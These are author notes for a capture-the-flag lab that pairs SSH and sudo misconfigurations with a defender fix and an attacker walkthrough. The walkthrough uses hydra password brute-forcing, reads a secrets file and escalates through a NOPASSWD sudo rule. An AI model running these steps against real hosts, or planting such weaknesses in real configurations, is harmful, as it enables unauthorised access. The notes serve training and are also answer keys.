# The Front Door: author notes (spoilers)

## Deliberate weaknesses on `target`

| # | Weakness | Where | Defender check |
|---|---|---|---|
| 1 | Root may log in over SSH | `/etc/ssh/sshd_config.d/00-legacy.conf` | `root-login` |
| 2 | Password logins enabled (`deploy` uses a random password from `wordlists/common.txt`) | same drop-in (it overrides the main config) | `password-auth`, `replay-ssh-attack` |
| 3 | `deploy ALL=(ALL) NOPASSWD: ALL` | `/etc/sudoers.d/deploy` | `deploy-sudo`, `replay-privesc` |
| 4 | Secrets file is `644 root:app` | `/etc/blueroom/secrets.env` | `secrets-perms` |

Service checks guard against "secure but broken": CI key login as `deploy`,
`sudo -n /usr/local/bin/restart-app` as `deploy`, `app` reading the secrets,
and `admin` having an authorized key.

## Intended defender solution

```sh
# 0. From your own machine, install a key first and test it in a 2nd terminal
ssh-copy-id -o ProxyJump=jump@127.0.0.1:2201 admin@target

# 1+2. Fix the drop-in, check syntax, reload the running server
sudo sh -c 'printf "PermitRootLogin no\nPasswordAuthentication no\n" > /etc/ssh/sshd_config.d/00-legacy.conf'
sudo sshd -t && sudo kill -HUP 1

# 3. Least privilege for CI
sudo visudo -f /etc/sudoers.d/deploy
#   deploy ALL=(root) NOPASSWD: /usr/local/bin/restart-app

# 4. Group-readable only
sudo chmod 640 /etc/blueroom/secrets.env
```

Traps that the checks catch: editing `/etc/ssh/sshd_config` (the drop-in wins),
not reloading sshd, `chmod 600` on the secrets (breaks the app), removing
deploy's sudo entirely (breaks CI), and turning off passwords with no key
installed.

## Intended attacker solution

Start on `workstation` via the jump host (`ssh -J jump@127.0.0.1:2201 player@workstation`).
Flags are placed at `/home/deploy/flag.txt` (600 deploy) and `/root/flag.txt` (600 root).

```sh
# 1. Recon: verify SSH is open and accepts password authentication
nmap -sV target
ssh -v -o PreferredAuthentications=none deploy@target

# 2. Initial access (exploits weakness #2): guess deploy's per-instance password
hydra -l deploy -P /usr/share/wordlists/common.txt -t 4 -f ssh://target

# 3. Log in as deploy and capture deploy's flag
ssh deploy@target
cat /home/deploy/flag.txt

# 4. Local enumeration (discovers weaknesses #3 and #4)
sudo -l
cat /etc/blueroom/secrets.env

# 5. Privilege escalation (exploits weakness #3): capture root's flag
sudo cat /root/flag.txt
```

Symmetry check: once the defender solution is applied, step 2 fails because live
`sshd` refuses passwords (`password-auth` and `replay-ssh-attack`), step 4 can
no longer read `/etc/blueroom/secrets.env` (`secrets-perms`), and step 5 fails
because `deploy` may only run `/usr/local/bin/restart-app` (`deploy-sudo` and
`replay-privesc`).
